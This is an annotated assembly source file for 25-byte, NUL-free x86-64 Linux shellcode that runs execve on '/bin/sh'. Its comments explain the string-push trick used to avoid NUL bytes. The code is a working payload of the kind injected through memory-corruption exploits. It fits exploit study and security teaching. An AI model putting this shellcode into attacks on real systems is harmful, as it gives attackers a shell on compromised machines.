; execve.asm — execve("/bin/sh", NULL, NULL) shellcode.
;
; Build:   nasm -f bin execve.asm -o execve.bin
;
; 25 bytes, no NUL bytes.
;
; The "//bin/sh" trick: "/bin/sh\0" has a NUL terminator and is 8 bytes
; including the NUL — but we can't have NUL bytes in the shellcode
; itself. So we use "//bin/sh" (8 bytes, no NUL anywhere) and push 0
; SEPARATELY to provide the C-string terminator.
;
; The 8 bytes "//bin/sh" reversed (for little-endian push) are
;   0x68 0x73 0x2f 0x6e 0x69 0x62 0x2f 0x2f
; which makes the 64-bit literal 0x68732f6e69622f2f. None of those
; bytes is 0x00.

bits 64
org 0

    xor   eax, eax                       ; rax = 0 (clears full 64 bits)
    push  rax                            ; push NUL terminator
    mov   rbx, 0x68732f6e69622f2f        ; mov-imm64 for "//bin/sh"
    push  rbx                            ; push the 8 chars onto the stack
    mov   rdi, rsp                       ; rdi = pointer to the string
    xor   esi, esi                       ; rsi = NULL (argv)
    xor   edx, edx                       ; rdx = NULL (envp)
    mov   al, 59                         ; rax = 59 (SYS_EXECVE)
    syscall
